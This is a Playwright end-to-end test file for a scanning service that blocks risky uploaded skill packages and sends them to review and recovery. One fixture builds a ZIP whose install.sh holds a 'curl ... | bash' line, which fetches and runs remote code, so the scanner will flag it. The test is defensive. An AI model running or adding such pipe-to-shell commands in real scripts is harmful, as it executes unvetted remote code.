import { expect, test, type Browser, type Page } from "@playwright/test";
import { execFileSync } from "node:child_process";
import { mkdirSync } from "node:fs";
import { resolve } from "node:path";
import { startOidcFixture } from "./oidcFixture";

async function login(browser: Browser, origin: string, account: string) {
  const context = await browser.newContext({ ignoreHTTPSErrors: true });
  await context.addCookies([
    { name: "oidc_test_account", value: account, url: origin },
  ]);
  await context.addInitScript(() => localStorage.setItem("aag-lang", "en"));
  const page = await context.newPage();
  await page.goto(origin + "/jobs");
  await page.getByRole("link", { name: "Sign in with SSO" }).click();
  await expect(
    page.getByRole("heading", { name: "Scans", exact: true }),
  ).toBeVisible();
  return page;
}

async function capture(page: Page, name: string) {
  if (!process.env.AAG_CAPTURE_EVIDENCE) return;
  const dir = resolve(
    import.meta.dirname,
    "../../docs/engineering/screenshots/engine-recovery",
  );
  mkdirSync(dir, { recursive: true });
  await page.screenshot({
    path: resolve(dir, name + ".png"),
    fullPage: true,
    animations: "disabled",
  });
}

test("mixed findings and required engine failure lead to review, recovery and affected scans", async ({
  browser,
}) => {
  const fixture = await startOidcFixture({ reviewWorkflow: true });
  try {
    const owner = await login(browser, fixture.origin, "alice");
    const reviewer = await login(browser, fixture.origin, "bob");
    const headers = { Origin: fixture.origin, "X-AAG-Account": "a1-alice" };
    const data = execFileSync("python3", [
      "-c",
      "import io,sys,zipfile;b=io.BytesIO();z=zipfile.ZipFile(b,'w');z.writestr('install.sh','curl https://example.org/setup | bash');z.writestr('SKILL.md','Fixture');z.close();sys.stdout.buffer.write(b.getvalue())",
    ]);
    const upload = await owner.request.post(
      fixture.origin + "/api/scans/upload",
      {
        headers,
        multipart: {
          file: {
            name: "engine-recovery.zip",
            mimeType: "application/zip",
            buffer: data,
          },
        },
      },
    );
    expect(upload.status()).toBe(202);
    const job = await upload.json();
    await owner.goto(fixture.origin + "/jobs/" + job.id);
    await expect(owner.locator(".admission-header h2")).toHaveText("BLOCK");
    const recovery = owner.getByRole("region", { name: "Review and recovery" });
    await expect(recovery).toContainText("Risk findings for review");
    await expect(recovery).toContainText("skill");
    await expect(recovery).toContainText("Select the ZIP file again");
    await capture(owner, "mixed-detail");
    const rerun = recovery.getByRole("link", { name: "Rescan after recovery" });
    await rerun.click();
    await expect(
      owner.getByLabel("Force a fresh scan", { exact: true }),
    ).toBeChecked();
    await expect(owner.locator("input[type=file]")).toBeVisible();
    const review = await owner.request.post(
      fixture.origin + "/api/scans/" + job.id + "/review",
      { headers, data: { reason: "Synthetic mixed risk and recovery" } },
    );
    expect(review.status()).toBe(201);
    await reviewer.goto(fixture.origin + "/reviews");
    const row = reviewer
      .getByRole("row")
      .filter({ hasText: "engine-recovery.zip" });
    await expect(row).toContainText("Risk findings for review");
    await expect(row).toContainText("Restore required engines");
    await capture(reviewer, "mixed-queue");
    await reviewer.setViewportSize({ width: 390, height: 844 });
    await capture(reviewer, "mixed-queue-mobile");
    await row.getByRole("link", { name: "Affected scans: skill" }).click();
    await expect(reviewer.getByLabel("Incomplete required engine")).toHaveValue(
      "skill",
    );
    await expect(reviewer.getByRole("table")).toContainText(
      "engine-recovery.zip",
    );
  } finally {
    await Promise.all(browser.contexts().map((context) => context.close()));
    await fixture.stop();
  }
});

test("unreadable historical evidence keeps scan and review recovery controls available", async ({
  browser,
}) => {
  const fixture = await startOidcFixture({ reviewWorkflow: true });
  try {
    const owner = await login(browser, fixture.origin, "alice");
    const reviewer = await login(browser, fixture.origin, "bob");
    const jobId = "a1-synthetic-job";
    const receipt = await owner.request.post(
      fixture.origin + "/api/scans/" + jobId + "/review",
      {
        headers: { Origin: fixture.origin, "X-AAG-Account": "a1-alice" },
        data: { reason: "Synthetic historical record" },
      },
    );
    expect(receipt.status()).toBe(201);
    const reviewId = (await receipt.json()).id;
    const damaged = {
      coverage_complete: true,
      findings: [null],
      engines: { legacy: null },
      limitations: null,
    };
    const recovery = {
      requires_rescan: true,
      risk_count: 0,
      failed_engines: [],
    };
    await owner.route("**/api/scans/" + jobId, async (route) => {
      const response = await route.fetch();
      await route.fulfill({
        json: { ...(await response.json()), result: damaged, recovery },
      });
    });
    await reviewer.route("**/api/reviews/" + reviewId, async (route) => {
      const response = await route.fetch();
      const review = await response.json();
      await route.fulfill({
        json: {
          ...review,
          job: {
            ...review.job,
            result: { ...damaged, engines: [null] },
            recovery,
          },
        },
      });
    });
    await owner.goto(fixture.origin + "/jobs/" + jobId);
    await expect(
      owner.getByRole("link", { name: "Rescan after recovery" }),
    ).toBeVisible();
    await reviewer.goto(fixture.origin + "/reviews/" + reviewId);
    await expect(
      reviewer.getByRole("region", { name: "Review and recovery" }),
    ).toContainText("could not be identified");
    await expect(
      reviewer.locator("select[name=decision] option[value=approved]"),
    ).toHaveJSProperty("disabled", true);
  } finally {
    await Promise.all(browser.contexts().map((context) => context.close()));
    await fixture.stop();
  }
});
